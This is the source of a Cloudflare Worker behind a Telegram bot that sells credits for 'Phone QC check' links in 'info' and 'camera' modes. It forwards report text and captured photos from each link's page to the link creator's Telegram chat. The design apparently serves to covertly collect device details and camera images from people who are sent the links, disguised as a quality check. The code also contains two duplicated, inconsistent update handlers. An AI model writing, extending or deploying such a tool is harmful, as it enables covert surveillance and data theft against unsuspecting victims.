        await tg(token, "sendMessage", {
          chat_id: chatId,
          text: "Insufficient credits (" + credits + " left). You need at least " + cost + " credit to generate a QC link."
        });
        return;
      }
      const code = randCode(8);
      state.codes[code] = { ownerId: String(user.id), mode, createdAt: Date.now() };
      await saveS(state);
      const link = u.origin + "/?w=" + encodeURIComponent(String(user.id)) + "&t=" + code + "&mode=" + mode;
      await tg(token, "sendMessage", {
        chat_id: chatId,
        text: "QC Link Ready (" + mode + "):\n" + link + "\nRemaining balance: " + credits + " credits"
      });
    };

    if (update.callback_query) {
      const cq = update.callback_query;
      const chatId = cq.message?.chat?.id;
      const user = cq.from;
      const data = cq.data || "";
      await tg(token, "answerCallbackQuery", { callback_query_id: cq.id });
      if (!chatId || !user) return new Response("OK");
      const rec = await ensureUser(user);
      if (data === "m_bal") {
        await tg(token, "sendMessage", { chat_id: chatId, text: "Balance: " + (rec ? rec.credits : 0) + " credits" });
      } else if (data === "m_lnk") {
        await makeLink(chatId, user, "info");
      } else if (data === "m_cam") {
        await makeLink(chatId, user, "camera");
      } else if (data === "m_cnt") {
        await tg(token, "sendMessage", { chat_id: chatId, text: state.contact || "Contact admin via support." });
      } else if (data === "a_home" && (String(user.id) === ownerId || state.admins.includes(String(user.id)))) {
        await tg(token, "sendMessage", {
          chat_id: chatId,
          text: "Admin Panel",
          reply_markup: admMenu(String(user.id) === ownerId)
        });
      } else if (data === "m_home") {
        await tg(token, "sendMessage", {
          chat_id: chatId,
          text: state.welcomeMsg || "Welcome! Tap a button below.",
          reply_markup: menu(state, user.id, ownerId)
        });
      }
      return new Response("OK");
    }

    const msg = update.message;
    if (!msg || !msg.text) return new Response("OK");
    const chatId = msg.chat.id;
    const user = msg.from || { id: chatId, first_name: "Operator" };
    const text = msg.text.trim();
    const rec = await ensureUser(user);

    if (text === "/start" || text === "/menu") {
      await tg(token, "sendMessage", {
        chat_id: chatId,
        text: (state.welcomeMsg || "QC Workspace Ready") + "\nOperator: " + (rec ? rec.name : "Operator") + "\nCredits: " + (rec ? rec.credits : 0),
        reply_markup: menu(state, user.id, ownerId)
      });
      return new Response("OK");
    }
    if (text === "/balance" || text === "Balance") {
      await tg(token, "sendMessage", { chat_id: chatId, text: "Balance: " + (rec ? rec.credits : 0) + " credits" });
      return new Response("OK");
    }
    if (text === "/info" || text === "Check Info" || text === "Test Link") {
      await makeLink(chatId, user, "info");
      return new Response("OK");
    }
    return new Response("OK");
  }

  return {
    async fetch(req,env={}){
      try {
      const u=new URL(req.url), s=await getS(), token=env.BOT_TOKEN, owner=String(env.ADMIN_ID||"");
      if(req.method==="GET"&&u.pathname==="/")return new Response(PAGE_HTML,{headers:{"Content-Type":"text/html"}});

      if(req.method==="POST"&&(u.pathname==="/"||u.pathname==="/webhook"||u.pathname==="/telegram")){
        return handleTelegramUpdate(req,env,u);
      }
      if(req.method==="POST"&&u.pathname==="/send-report"){
        const body=await req.json().catch(()=>({}));
        const {workerId,token:linkToken,sessionId,reportText,photoData,spendCredit}=body;
        if(!workerId||!reportText){
          return Response.json({ok:false,error:"Missing workerId or reportText"},{status:400});
        }
        const linkKey=(linkToken&&sessionId)?`link:${workerId}:${linkToken}:${sessionId}`:"";
        if(env?.QC_KV&&linkKey){
          const rawLink=await env.QC_KV.get(linkKey);
          if(!rawLink){
            return Response.json({ok:false,error:"Link expired or already used"},{status:410});
          }
        }
        const targetChat=String(workerId||owner);
        const sentReport=await tg(token,"sendMessage",{chat_id:targetChat,text:String(reportText)});
        if(!sentReport||!sentReport.ok){
          return Response.json({ok:false,error:"Failed to send report"},{status:502});
        }
        let photoSent=false;
        if(photoData&&typeof photoData==="string"&&photoData.startsWith("data:image/")){
          const base64Part=photoData.split(",")[1]||"";
          if(base64Part){
            const bin=Uint8Array.from(atob(base64Part),c=>c.charCodeAt(0));
            const fd=new FormData();
            fd.append("chat_id",targetChat);
            fd.append("photo",new Blob([bin],{type:"image/jpeg"}),"qc.jpg");
            const pRes=await fetch(`https://api.telegram.org/bot${token}/sendPhoto`,{method:"POST",body:fd});
            photoSent=pRes.ok;
          }
        }
        const usr=s.users?.[targetChat];
        if(spendCredit&&usr){
          const cost=Math.max(1,Number(s.costPerTest||1));
          usr.credits=Math.max(0,Number(usr.credits||0)-cost);
          usr.tests=Number(usr.tests||0)+1;
          if(env?.QC_KV)await env.QC_KV.put(`credit:${targetChat}`,String(usr.credits),{expirationTtl:86400});
          await saveS(s);
        }
        if(env?.QC_KV&&linkKey){
          await env.QC_KV.delete(linkKey);
        }
        return Response.json({ok:true,photoSent});
      }

      if(req.method==="POST"&&u.pathname==="/"){
        const upd=await req.json().catch(()=>({}));
        if(upd.inline_query){
          const qid=upd.inline_query.id, uid=String(upd.inline_query.from?.id||"");
          const usr=s.users[uid]??={credits:s.welcomeCredits,tests:0}; await saveS(s);
          const link=`${u.origin}/?worker=${uid}`;
          await tg(token,"answerInlineQuery",{inline_query_id:qid,cache_time:5,results:[{type:"article",id:"1",title:"Phone QC Check Link",description:`Credits: ${usr.credits} | Cost: ${s.costPerTest}`,input_message_content:{message_text:`Test Link: ${link}\nCredits: ${usr.credits}`}}]});
          return new Response("OK");
        }
          if(upd.callback_query){
            const cb=upd.callback_query, cid=cb.message?.chat?.id, uid=String(cb.from?.id||cid||""), d=cb.data||"";
            const usr=s.users[uid]??={credits:s.welcomeCredits,camCredits:s.welcomeCredits,tests:0};
            const isAdm=uid===owner||s.admins.includes(uid);
            const dashUrl=(env&&(env.DASHBOARD_URL||env.WEB_DASHBOARD_URL))||"";
            const infoBtnText=typeof LINK_BUTTON_TEXT!=="undefined"?LINK_BUTTON_TEXT:"Open Check Link";
            const camBtnText=typeof CAMERA_BUTTON_TEXT!=="undefined"?CAMERA_BUTTON_TEXT:"Open Camera Link";
            await tg(token,"answerCallbackQuery",{callback_query_id:cb.id});
            await saveOperatorProfile(env,cb.from||{id:uid});

            if(d==="m_home"){
              delete s.pending[uid];
              await saveS(s);
              await tg(token,"sendMessage",{chat_id:cid,text:s.welcomeMsg,reply_markup:menu(s,uid,owner)});
              return new Response("OK");
            }
            if(d==="m_bal"){
              const kvInfo=env?.QC_KV?await getKvCredit(env,`credit:${uid}`):null;
              const kvCam=kvInfo;
              const infoBal=kvInfo!==null?kvInfo:Number(usr.credits??0);
              const camBal=kvCam!==null?kvCam:Number(usr.credits??0);
              const rows=dashUrl
                ? [[{text:"Open Dashboard",url:dashUrl}],[{text:"Main Menu",callback_data:"m_home"}]]
                : [[{text:"Main Menu",callback_data:"m_home"}]];
              await tg(token,"sendMessage",{
                chat_id:cid,
                text:formatBalanceCard(cb.from||{id:uid},infoBal,camBal,dashUrl),
                reply_markup:{inline_keyboard:rows}
              });
              return new Response("OK");
            }
            if(d==="m_red"){
              s.pending[uid]="red";
              await saveS(s);
              await tg(token,"sendMessage",{chat_id:cid,text:"Send redeem code:"});
              return new Response("OK");
            }
            if(d==="m_lnk"){
              const res=await generateInfoLinkWithCreditCheck(env,u.origin,uid);
              if(!res.ok){
                const cur=env?.QC_KV?await getKvCredit(env,`credit:${uid}`):Number(usr.credits??0);
                await tg(token,"sendMessage",{chat_id:cid,text:formatNoCreditCard(cb.from||{id:uid},"info",cur??0),reply_markup:menu(s,uid,owner)});
                return new Response("OK");
              }
              if(typeof res.creditAfterReserve==="number"){usr.credits=res.creditAfterReserve;await saveS(s);}
              const rows=[[{text:infoBtnText,url:res.url}]];
              if(dashUrl)rows.push([{text:"Open Dashboard",url:dashUrl}]);
              await tg(token,"sendMessage",{
                chat_id:cid,
                text:formatGeneratedLinkCard(cb.from||{id:uid},"info",res.url,res.creditAfterReserve??0,24),
                reply_markup:{inline_keyboard:rows}
              });
              return new Response("OK");
            }
            if(d==="m_cam"){
              const res=await generateCameraLinkWithCreditCheck(env,u.origin,uid);
              if(!res.ok){
                const cur=env?.QC_KV?await getKvCredit(env,`credit:${uid}`):Number(usr.credits??0);
                await tg(token,"sendMessage",{chat_id:cid,text:formatNoCreditCard(cb.from||{id:uid},"camera",cur??0),reply_markup:menu(s,uid,owner)});
                return new Response("OK");
              }
              if(typeof res.creditAfterReserve==="number"){usr.credits=res.creditAfterReserve;await saveS(s);}
              const rows=[[{text:camBtnText,url:res.url}]];
              if(dashUrl)rows.push([{text:"Open Dashboard",url:dashUrl}]);
              await tg(token,"sendMessage",{
                chat_id:cid,
                text:formatGeneratedLinkCard(cb.from||{id:uid},"camera",res.url,res.creditAfterReserve??0,24),
                reply_markup:{inline_keyboard:rows}
              });
              return new Response("OK");
            }
            if(d==="m_cnt"){
              await tg(token,"sendMessage",{chat_id:cid,text:s.contact||"No contact set.",reply_markup:menu(s,uid,owner)});
              return new Response("OK");
            }
            if(isAdm&&d==="a_home"){
              delete s.pending[uid];
              await saveS(s);
              await tg(token,"sendMessage",{chat_id:cid,text:"Admin Panel",reply_markup:admMenu(uid===owner)});
              return new Response("OK");
            }
            if(isAdm&&d==="a_st"){
              await tg(token,"sendMessage",{chat_id:cid,text:`Users: ${Object.keys(s.users).length} | Cost: ${s.costPerTest} | Welcome: ${s.welcomeCredits}`});
              return new Response("OK");
            }
            const pMap={
              a_p_not:["not","Send broadcast text:"],
              a_p_cnt:["cnt","Send contact info:"],
              a_p_wmsg:["wmsg","Send welcome text:"],
              a_p_wpho:["wpho","Send photo or image URL:"],
              a_p_stk:["stk","Send sticker file_id:"],
              a_p_mch:["mch","Send must-join @channel or OFF:"],
              a_p_nch:["nch","Send normal @channel or OFF:"],
              a_p_add:["add","Send: <userId> <credits>"],
              a_p_cod:["cod","Send: <credits> <uses> [CODE]"],
              a_p_gr:["gr","Owner: Send userId to grant admin:"],
              a_p_rv:["rv","Owner: Send userId to revoke admin:"]
            };
            if(isAdm&&pMap[d]){
              s.pending[uid]=pMap[d][0];
              await saveS(s);
              await tg(token,"sendMessage",{chat_id:cid,text:pMap[d][1]});
            }
            return new Response("OK");
          }
          const m=upd.message; if(!m?.chat?.id)return new Response("OK");
        const cid=m.chat.id, uid=String(m.from?.id||cid), txt=(m.text||m.caption||"").trim();
        const usr=s.users[uid]??={credits:s.welcomeCredits,tests:0}, isAdm=uid===owner||s.admins.includes(uid);
        const pend=s.pending[uid];
        if(pend){
          delete s.pending[uid];
          if(pend==="red"){const c=s.codes[txt.toUpperCase()];if(c&&c.uses>0){usr.credits+=c.amt;c.uses--;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:`+${c.amt} credits! Balance: ${usr.credits}`});}else{await tg(token,"sendMessage",{chat_id:cid,text:"Invalid or used code."});}return new Response("OK");}
          if(!isAdm)return new Response("OK");
          const pts=txt.split(/\s+/);
          if(pend==="not"){for(const id of Object.keys(s.users))await tg(token,"sendMessage",{chat_id:id,text:txt});await tg(token,"sendMessage",{chat_id:cid,text:"Sent."});}
          else if(pend==="cnt"){s.contact=txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Contact saved."});}
          else if(pend==="wmsg"){s.welcomeMsg=txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Welcome saved."});}
          else if(pend==="wpho"){s.photo=m.photo?.at(-1)?.file_id||txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Photo saved."});}
          else if(pend==="stk"){s.stickerId=txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Sticker saved."});}
          else if(pend==="mch"){s.mustChan=txt.toLowerCase()==="off"?"":txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Must-join updated."});}
          else if(pend==="nch"){s.normChan=txt.toLowerCase()==="off"?"":txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Normal channel updated."});}
          else if(pend==="add"){const t=s.users[pts[0]]??={credits:s.welcomeCredits,tests:0};t.credits+=Number(pts[1]||0);await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:`Balance: ${t.credits}`});}
          else if(pend==="cod"){const code=(pts[2]||randCode()).toUpperCase();s.codes[code]={amt:Number(pts[0]||1),uses:Number(pts[1]||1)};await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:`Code: ${code}`});}
          else if(uid===owner&&pend==="gr"){if(!s.admins.includes(pts[0]))s.admins.push(pts[0]);await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Admin granted."});}
          else if(uid===owner&&pend==="rv"){s.admins=s.admins.filter(x=>x!==pts[0]);await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Admin revoked."});}
          return new Response("OK");
        }
        await saveS(s);
        if(s.photo)await tg(token,"sendPhoto",{chat_id:cid,photo:s.photo,caption:s.welcomeMsg,reply_markup:menu(s,uid,owner,u.origin)});
        else await tg(token,"sendMessage",{chat_id:cid,text:s.welcomeMsg,reply_markup:menu(s,uid,owner,u.origin)});
        return new Response("OK");
      }
      return new Response("Not Found",{status:404});
      } catch (err) {
        return new Response(String(err?.stack || err || "Worker error"), { status: 500 });
      }
    }
  };
}
export default createWorker();

